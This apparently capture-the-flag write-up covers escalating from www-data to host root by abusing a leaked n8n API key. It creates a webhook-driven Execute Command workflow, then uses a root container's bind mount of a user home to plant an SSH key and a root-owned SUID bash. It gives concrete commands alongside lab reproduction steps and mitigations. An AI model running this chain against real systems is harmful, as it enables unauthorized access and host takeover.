# n8n API Abuse → Container Root → Host Bind-Mount Privilege Escalation

## The Core Idea

This escalation was a chain of **misconfigured trust boundaries** rather than a kernel exploit.

The application process first provided command execution as `www-data`. That account could reach an n8n instance listening only on localhost because the application and n8n ran on the same host. A leaked n8n API key then allowed creation and activation of an arbitrary workflow.

The workflow contained an **Execute Command** node and ran commands as root inside the n8n container.

The container was not isolated safely. Its `/root` directory was bind-mounted to the host user's home directory:

```text
Container path: /root
Host path:      /home/kpark
```

Container root could therefore modify files in `/home/kpark` on the host. That allowed two separate actions:

1. write an SSH public key to the host user's `authorized_keys` file;
2. change the owner and SUID bit of a Bash copy stored in the same directory.

The complete chain was:

```text
www-data command execution
        |
        v
Access localhost-only n8n API
        |
        v
Use leaked API key to create an active workflow
        |
        v
Webhook -> Execute Command
        |
        v
Root command execution inside the container
        |
        v
/root bind-mounted to host /home/kpark
        |
        +--> install SSH key as kpark
        |
        +--> create root-owned SUID Bash on the host
        |
        v
bash -p -> effective UID 0
```

> **Transferable principle:** container root is not automatically harmless. A root process in a container can affect the host through writable bind mounts, device access, excessive capabilities, or the Docker socket. Container isolation only works when the boundary is configured correctly.

---

## Prerequisites Checklist

- [ ] An initial shell or command-execution primitive exists as a low-privileged account.
- [ ] The target exposes an internal n8n instance on localhost or another reachable interface.
- [ ] A valid n8n API key is available.
- [ ] The API key can read or modify workflows, or the n8n interface allows equivalent workflow creation.
- [ ] The n8n container has an Execute Command node available.
- [ ] The workflow executes commands as a privileged container user.
- [ ] A writable host directory is bind-mounted into the container.
- [ ] The mounted directory belongs to a host user that can log in through SSH.
- [ ] SUID execution is permitted on the mounted filesystem.

The chain fails if any of these conditions is removed. The API key alone is not enough if it cannot create workflows, and container root alone is not enough if it has no useful host-facing mount.

---

## Background — n8n Workflows and Execution Context

n8n is a workflow automation platform. A workflow is a graph of nodes connected by data flow. A webhook node receives an HTTP request, and later nodes process the request body.

A simplified workflow for this technique is:

```text
Webhook -> Execute Command
```

The webhook receives JSON such as:

```json
{
  "cmd": "id; true"
}
```

The Execute Command node evaluates the command field and passes it to the system shell.

The important security properties are:

- the workflow is reachable by an attacker-controlled request;
- the command is derived from request data;
- the Execute Command node is enabled;
- n8n runs the node with more privileges than the caller.

A webhook does not automatically run as root. The effective identity comes from the n8n process or the execution environment. In this case, the node reported:

```text
uid=0(root) gid=0(root) groups=0(root)
```

That was root **inside the container**. The bind mount was what turned that container privilege into host impact.

---

## Step 1 — Confirm the Initial Execution Context

The initial command execution came from the booking application's QR check-in path. The forged QR command executed as `www-data`:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Before targeting n8n, establish where the command is running:

```bash
id
whoami
hostname
pwd
```

Then enumerate local services:

```bash
ss -lntp 2>/dev/null
```

The relevant listeners were:

```text
127.0.0.1:3000  htb-air
127.0.0.1:3306  MySQL
127.0.0.1:5678  n8n
```

A service bound to `127.0.0.1` is not reachable directly from the attacker's machine, but it is reachable from a command running on the host:

```bash
curl -i http://127.0.0.1:5678/
```

> **Lesson:** after obtaining code execution, enumerate from the compromised process's network namespace. Localhost services often contain administrative interfaces that are intentionally hidden from external users.

---

## Step 2 — Check the n8n API

The recovered environment contained an n8n API key. The API was queried from the `www-data` execution context:

```bash
curl -sS http://127.0.0.1:5678/api/v1/workflows \
  -H 'X-N8N-API-KEY: <N8N_API_KEY>'
```

A successful response returned existing workflows, including:

```text
Schedule Change Alerter
Daily Ops Summary
Booking Confirmation
No-Show Detector
Check-In Notify
```

This confirmed three important facts:

1. the n8n service was reachable;
2. the API key was valid;
3. the key granted more than unauthenticated access.

The n8n API version and endpoint layout can vary. If `/api/v1/workflows` returns a version or authorization error, first inspect the n8n version and documentation available on the target. Do not assume that an API key valid for one installation has the same permissions on another.

### What to test safely

Start with read-only requests:

```bash
# Check the base service
curl -i http://127.0.0.1:5678/

# List workflows
curl -sS http://127.0.0.1:5678/api/v1/workflows \
  -H 'X-N8N-API-KEY: <N8N_API_KEY>'
```

Look for:

- HTTP status `200` rather than `401` or `403`;
- workflow identifiers;
- whether the response includes node definitions;
- whether existing workflows use webhooks;
- whether the API exposes create, update, activate, or execute operations.

Avoid changing existing production workflows. Create a separate test workflow with a distinctive name and remove it during cleanup when working in an authorized environment.

---

## Step 3 — Understand the Privilege Boundary

There were three identities in this stage:

```text
www-data        host application user
root            n8n container user
kpark           host user
```

They must not be treated as the same account:

| Identity | Where it runs | Relevant access |
|---|---|---|
| `www-data` | host application | can send requests to localhost n8n |
| `root` | n8n container | can execute commands and modify `/root` in the container |
| `kpark` | host | owns `/home/kpark` and can log in over SSH |

The n8n workflow first crossed from `www-data` into container root. The bind mount then crossed from the container filesystem into the host filesystem. SSH provided a normal host session as `kpark`. Finally, the SUID binary crossed from `kpark` to host root.

The chain can be represented as:

```text
host low privilege
    -> privileged service API
    -> container root
    -> writable host mount
    -> host user
    -> SUID file owned by root
    -> host root
```

This separation is useful when troubleshooting. If a command works inside the container but a file does not appear on the host, the mount assumption or path mapping is wrong.

---

## Step 4 — Create a Controlled Execute Command Workflow

The existing `Check-In Notify` workflow demonstrated that webhook triggers were supported. A separate workflow named `pwn-exec` was created through the API:

```text
Workflow ID: Cw89lqmVL2LZUaCX
Webhook:    /webhook/pwnexec
Nodes:      Webhook -> Execute Command
Status:     active
```

The Execute Command node used the webhook body:

```text
={{ $json["body"]["cmd"] }}
```

The expression reads the `cmd` property from the incoming JSON body and uses it as the command to execute.

A generic API request to create a workflow has this shape, although exact fields vary by n8n version:

```bash
curl -sS -X POST http://127.0.0.1:5678/api/v1/workflows \
  -H 'X-N8N-API-KEY: <N8N_API_KEY>' \
  -H 'Content-Type: application/json' \
  --data @workflow.json
```

A workflow export or API response can be used to determine the exact node schema for the installed version. The important logical structure is:

```text
Webhook trigger
    -> command node whose command is derived from webhook JSON
```

When testing in a lab, begin with a harmless identity command:

```text
id; true
```

The final `true` matters. Shell commands such as `grep` return a non-zero exit status when they find no match. n8n treats a non-zero Execute Command result as a node failure, even when the output was otherwise useful.

> **Lesson:** command output and command success are separate signals. When an automation platform stops on non-zero exit codes, make diagnostic pipelines end with a known-success command while debugging.

---

## Step 5 — Trigger the Webhook from the Existing Foothold

The webhook was reachable from the `www-data` command context:

```bash
curl -sS -X POST http://127.0.0.1:5678/webhook/pwnexec \
  -H 'Content-Type: application/json' \
  --data '{"cmd":"id; true"}'
```

The response confirmed command execution inside the n8n container:

```json
{
  "exitCode": 0,
  "stderr": "",
  "stdout": "uid=0(root) gid=0(root) groups=0(root)"
}
```

This response established the execution context directly. It was stronger evidence than inferring privilege from file permissions because it showed the actual process identity.

Useful non-destructive validation commands include:

```text
id; true
hostname; true
pwd; true
cat /etc/os-release; true
mount; true
```

The `mount` output was particularly important because it showed the relationship between the container's `/root` and the host's `/home/kpark`.

### Why the workflow ran as root

The Execute Command node inherited the privileges of the n8n process. In this deployment, n8n ran as root inside its container. That was an unsafe configuration because the workflow API allowed an attacker to create a command-executing workflow.

The security boundary should have been:

```text
untrusted webhook data -> ordinary application action
```

Instead, it became:

```text
untrusted webhook data -> shell command -> root container process
```

---

## Step 6 — Identify the Dangerous Bind Mount

A container mount maps a path from the host into the container. For example:

```text
-v /home/kpark:/root
```

means:

```text
Host:      /home/kpark
Container: /root
```

The same files are visible through both paths. The container does not receive a separate copy. A root process in the container can therefore change ownership, permissions, and contents of the host files if the mount is writable and the underlying filesystem permits those operations.

The mapping was verified by listing the container's `/root` directory:

```text
/root/user.txt
/root/.n8n
/root/.cache
```

The existence of the user's files under container `/root` indicated that the directory was not an ordinary container-only home directory.

A more direct lab check is to create a harmless marker through the workflow:

```text
echo marker > /root/mount-test; true
```

Then verify from the host user session:

```bash
ls -l /home/kpark/mount-test
cat /home/kpark/mount-test
```

Remove the marker afterward in an authorized lab.

### Why a writable mount is dangerous

The container root process can perform operations such as:

```text
create files
overwrite files
change ownership
change permission bits
replace SSH configuration
replace shell startup files
create SUID binaries
```

The risk depends on the host path. A mount of a temporary application directory may be limited. A mount of `/root`, `/home`, `/etc`, `/var/run`, or the Docker socket can be equivalent to handing the container administrative control over the host.

---

## Step 7 — Obtain a Stable Host Session as kpark

The first useful host-side action was to install an SSH public key for `kpark`.

Generate a test key pair on the authorized assessment machine:

```bash
mkdir -p /tmp/takeoff-ssh
chmod 700 /tmp/takeoff-ssh
ssh-keygen -t ed25519 -N '' \
  -f /tmp/takeoff-ssh/id_ed25519
```

The public key was written through the root workflow to the container path:

```text
/root/.ssh/authorized_keys
```

The bind mount made the same file appear on the host as:

```text
/home/kpark/.ssh/authorized_keys
```

The directory and file needed the correct ownership and permissions:

```text
/root/.ssh                   0700  kpark:kpark
/root/.ssh/authorized_keys   0600  kpark:kpark
```

The equivalent root workflow command was conceptually:

```text
mkdir -p /root/.ssh
cat > /root/.ssh/authorized_keys <<'EOF'
<authorized public key>
EOF
chown -R 1001:1001 /root/.ssh
chmod 700 /root/.ssh
chmod 600 /root/.ssh/authorized_keys
true
```

The numeric UID and GID must match the host user. The exact values can be determined from the target's `/etc/passwd` or from the ownership of the mounted directory. In this case, `kpark` used UID and GID `1001`.

Connect from the assessment machine:

```bash
ssh -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/tmp/takeoff-ssh/known_hosts \
    -o IdentitiesOnly=yes \
    -i /tmp/takeoff-ssh/id_ed25519 \
    kpark@10.129.137.191
```

Verify the session:

```bash
id
whoami
hostname
```

Expected identity:

```text
uid=1001(kpark) gid=1001(kpark) groups=1001(kpark)
kpark
takeoff.htb
```

### Why fix ownership and permissions?

OpenSSH commonly rejects an `authorized_keys` file when the path is writable by an unexpected user or group. The first attempt prompted for a password because the file and directory ownership did not satisfy SSH's safety checks.

This is a useful diagnostic distinction:

```text
Key not offered              -> client/key selection issue
Permission denied             -> key rejected or account policy
Password prompt after key     -> server did not accept the public key
```

Use verbose SSH output when needed:

```bash
ssh -vvv -o IdentitiesOnly=yes \
    -i /tmp/takeoff-ssh/id_ed25519 \
    kpark@10.129.137.191
```

---

## Step 8 — Create the SUID Bash Binary

The host user could write to `/home/kpark`, so Bash was copied there:

```bash
cp /bin/bash /home/kpark/bash
chmod 755 /home/kpark/bash
```

At this point, the file was owned by `kpark` and did not provide elevation.

The same file appeared inside the container as:

```text
/root/bash
```

The root Execute Command node changed its ownership and special permission bit:

```bash
chown root:root /root/bash
chmod 4755 /root/bash
```

The corresponding host file became:

```text
-rwsr-xr-x 1 root root ... /home/kpark/bash
```

The permission value `4755` has two parts:

```text
4     SUID bit
755   owner/group/other permissions
```

The symbolic output shows the SUID bit by replacing the owner's execute bit with `s`:

```text
-rwsr-xr-x
  ^
  SUID set
```

Verify from the `kpark` SSH session:

```bash
ls -l /home/kpark/bash
```

### Why a copied Bash binary works

When a file with the SUID bit is executed, the process's effective UID becomes the file owner's UID. Since the copied binary was owned by root, executing it gave the process effective UID 0.

The binary must be on a filesystem that permits SUID execution. If the mount has the `nosuid` option, the permission bit may appear in the listing but will not change the process's effective identity.

Check the mount options if necessary:

```bash
findmnt -no TARGET,OPTIONS /home/kpark
```

The target permitted SUID execution.

---

## Step 9 — Preserve Privileges with `bash -p`

Run the SUID copy with Bash's privileged mode:

```bash
/home/kpark/bash -p
```

Then verify both the real and effective identities:

```bash
id
whoami
```

The important distinction is:

```text
real UID      1001 (kpark)
effective UID 0    (root)
```

The effective UID controls most filesystem permission checks. Bash's `-p` option prevents Bash from dropping the elevated effective UID during startup.

A plain invocation may not preserve the privilege:

```bash
/home/kpark/bash
```

The privileged invocation is:

```bash
/home/kpark/bash -p
```

This completed the escalation to host root.

---

## Why This Works — The Conditions

| Condition | Why it matters |
|---|---|
| n8n is reachable from the initial foothold | allows the attacker to interact with the internal service |
| The API key can create or activate workflows | permits attacker-controlled workflow logic |
| Execute Command is enabled | provides operating-system command execution |
| n8n runs as container root | gives the workflow authority over the mounted files |
| The container has a writable host bind mount | turns container file operations into host file operations |
| The mount exposes a host user's home directory | provides SSH configuration and a writable location |
| SUID is permitted on the mount | allows a root-owned binary to retain effective UID 0 |
| Bash supports privileged mode | preserves the elevated effective UID |

Remove any one condition and this exact chain breaks:

- Read-only n8n API → cannot create the arbitrary workflow.
- No Execute Command node → API access does not directly become OS command execution.
- n8n runs as an unprivileged user → `chown root:root` and SUID changes fail or remain low privilege.
- No host bind mount → container root remains inside the container.
- Read-only or `nosuid` mount → the SUID technique fails.
- No SSH service or usable host account → the workflow may still write files, but stable host access requires another route.

The key failure was not just that n8n ran as root. It was that a root-capable automation service had a writable view of a sensitive host directory.

---

## Common Dead Ends and What They Teach

### Trying to use the Docker socket directly

The host had `/var/run/docker.sock`, but `www-data` was not in the `docker` group:

```text
permission denied while trying to connect to the Docker API
```

The socket's presence alone was not sufficient.

**Lesson:** verify both the interface and the caller's permissions. A privileged socket is useful only when the current identity can access it.

### Assuming container root equals host root

The first workflow response showed `uid=0(root)`, but that identity was inside the n8n container.

**Lesson:** always inspect namespaces, mounts, and capabilities. Container root and host root are different until a host-facing weakness connects them.

### Sending a diagnostic command that exits non-zero

A command ending in `grep` caused n8n to return:

```json
{"message":"Error in workflow"}
```

The command had reached the Execute Command node, but the node treated the non-zero exit status as failure.

**Lesson:** distinguish transport errors, workflow errors, and command exit codes. End diagnostic commands with `true` when the output matters more than the exit status.

### Writing `authorized_keys` with the wrong permissions

The first SSH attempt prompted for a password because the `.ssh` directory and key file were not owned or permissioned correctly.

**Lesson:** SSH protects users from unsafe key files. Check ownership and modes on every directory in the path.

### Running Bash without `-p`

A SUID Bash copy may drop privileges when invoked normally.

**Lesson:** confirm the effective UID and use the program's documented privileged mode where appropriate.

### Assuming a writable mount permits SUID

Some filesystems are mounted with `nosuid`, which disables the effect of SUID bits.

**Lesson:** inspect mount options instead of relying only on `ls -l`.

---

## Safe Local Reproduction

The behavior can be reproduced in a disposable local lab. Do not bind-mount a real home directory or `/root` on a production host.

### Minimal container demonstration

Create a temporary host directory:

```bash
mkdir -p /tmp/n8n-mount-demo
printf 'demo user data\n' > /tmp/n8n-mount-demo/original.txt
```

Start a disposable container with that directory mounted at `/root`:

```bash
docker run --rm -it \
  --mount type=bind,src=/tmp/n8n-mount-demo,dst=/root \
  debian:stable-slim bash
```

Inside the container, verify the mapping:

```bash
cat /root/original.txt
printf 'created by container root\n' > /root/container-created.txt
ls -ln /root/container-created.txt
```

On the host, in another terminal:

```bash
cat /tmp/n8n-mount-demo/container-created.txt
ls -ln /tmp/n8n-mount-demo/container-created.txt
```

The file created by container root is visible on the host. This demonstrates the core mount property without touching a real user directory.

### Demonstrate ownership changes safely

Inside the disposable container:

```bash
chown 0:0 /root/container-created.txt
chmod 4755 /root/container-created.txt
ls -ln /root/container-created.txt
```

The host sees the same metadata:

```bash
ls -ln /tmp/n8n-mount-demo/container-created.txt
```

Do not use a copied shell in a shared or production directory. The point of this test is only to demonstrate that a writable bind mount shares file metadata between namespaces.

### Safer n8n test design

If reproducing the workflow behavior locally, use:

- a disposable n8n instance;
- a non-root container user;
- a temporary bind mount under `/tmp`;
- a command that prints `id` and a marker file;
- no host SSH keys, credentials, or real home directories.

The vulnerable design is demonstrated by the combination of:

```text
attacker-controlled webhook body
    -> Execute Command node
    -> command executes in the n8n process context
```

The privilege escalation requires the additional unsafe mount and root execution configuration.

---

## Detection and Defensive Mitigations

### Do not expose arbitrary workflow administration to application credentials

The API key should be scoped to the smallest set of operations required. A key used by the booking application should not be able to:

- create workflows;
- update workflows;
- activate workflows;
- execute arbitrary commands;
- access unrelated workflow data.

Rotate the exposed key after an incident. Removing it from the environment alone is not enough if the old key remains valid.

### Disable or restrict Execute Command

The Execute Command node is a high-impact capability. Disable it when it is not required. If it is required:

- run commands through a fixed allowlist;
- avoid interpolating request data into shell strings;
- use fixed argument arrays rather than a shell;
- run the node as an unprivileged service account;
- isolate command execution in a dedicated sandbox.

This is unsafe:

```text
={{ $json["body"]["cmd"] }}
```

A safer design maps a small action name to a fixed server-side operation:

```text
request action: "refresh_booking"
server mapping: /usr/local/bin/refresh-booking --id <validated-id>
```

The request should never choose the complete shell command.

### Run n8n as a non-root user

Use a dedicated UID/GID with only the files and network access needed by n8n. Container root should not be required for ordinary workflow execution.

Running n8n as a non-root user would have prevented the ownership and SUID changes in this chain, although it would not by itself fix the arbitrary command execution vulnerability.

### Remove dangerous bind mounts

Do not mount a host user's home directory into a container, especially at `/root` in a root container. Prefer:

- named volumes with explicit ownership;
- read-only mounts where possible;
- a dedicated empty data directory;
- narrowly scoped application paths;
- separate backup or export mechanisms.

A safe mount should not expose SSH configuration, shell binaries, credentials, or system administration paths.

### Use read-only and `nosuid` mount options

Where a mount is required, consider:

```text
read-only
nosuid
nodev
noexec
```

The options must match the application's needs. `noexec` can interfere with legitimate data paths, but `nosuid` is particularly relevant to preventing SUID-based escalation.

Mount options are defense in depth. They do not replace running the service without root privileges and removing unnecessary host mounts.

### Do not expose the Docker socket

Mounting `/var/run/docker.sock` effectively grants control over the Docker daemon to any process that can access the socket. That can usually become host root.

If a workflow needs container operations, use a narrowly scoped service or remote API with explicit authorization rather than exposing the host Docker socket.

### Protect secrets in environment variables

The n8n API key and the QR signing key were available through the application's process environment. Use a secret manager or protected file with strict permissions where practical. More importantly, prevent application vulnerabilities from reading arbitrary process files.

Rotate secrets after exposure and audit where each key was used.

### Monitor workflow and filesystem changes

Useful detections include:

- creation or activation of unexpected workflows;
- new webhook paths;
- Execute Command nodes added to workflows;
- API requests using administrative keys from the application account;
- commands executed by the n8n process;
- writes to `.ssh/authorized_keys`;
- new root-owned SUID files under user home directories;
- changes to bind mounts or container configuration.

Forensic checks on the affected host should include:

```bash
find /home -xdev -perm -4000 -type f -ls 2>/dev/null
find /home -path '*/.ssh/authorized_keys' -type f -ls 2>/dev/null
```

---

## Quick Reference

```bash
# 1. Identify local services from the initial foothold
id
ss -lntp 2>/dev/null

# 2. Test the internal n8n API with the recovered key
curl -sS http://127.0.0.1:5678/api/v1/workflows \
  -H 'X-N8N-API-KEY: <N8N_API_KEY>'

# 3. Trigger the lab workflow with a successful diagnostic command
curl -sS -X POST http://127.0.0.1:5678/webhook/pwnexec \
  -H 'Content-Type: application/json' \
  --data '{"cmd":"id; true"}'

# 4. Generate an assessment SSH key
ssh-keygen -t ed25519 -N '' -f /tmp/takeoff-ssh/id_ed25519

# 5. After the root workflow installs the public key, connect as the host user
ssh -o IdentitiesOnly=yes \
    -i /tmp/takeoff-ssh/id_ed25519 \
    kpark@10.129.137.191

# 6. Verify the SUID file from the host session
ls -l /home/kpark/bash
findmnt -no TARGET,OPTIONS /home/kpark

# 7. Preserve SUID Bash privileges
/home/kpark/bash -p
id
```

The paths, API version, workflow schema, username, and mount mapping are target-specific. Verify them rather than copying them blindly to another n8n installation.

---

## Core Takeaways

1. An internal service is still part of the attack surface when an existing foothold can reach localhost.
2. An API key must be evaluated by its actual permissions, not just by whether it authenticates.
3. A workflow that places request data directly into an Execute Command node is an OS command-injection primitive.
4. Container root is a separate identity from host root, but writable host mounts can connect them.
5. A bind mount shares file contents, ownership, and permission metadata between host and container.
6. Installing an SSH key provides stable host access; changing a host-mounted file's ownership and SUID bit provides elevation.
7. `bash -p` preserves the effective UID of a SUID Bash binary.
8. The strongest fixes are to remove arbitrary command execution, run n8n unprivileged, and eliminate sensitive writable host mounts.
9. Defense in depth still matters: least-privilege API keys, secret rotation, `nosuid` mounts, audit logging, and SUID-file monitoring all reduce impact.
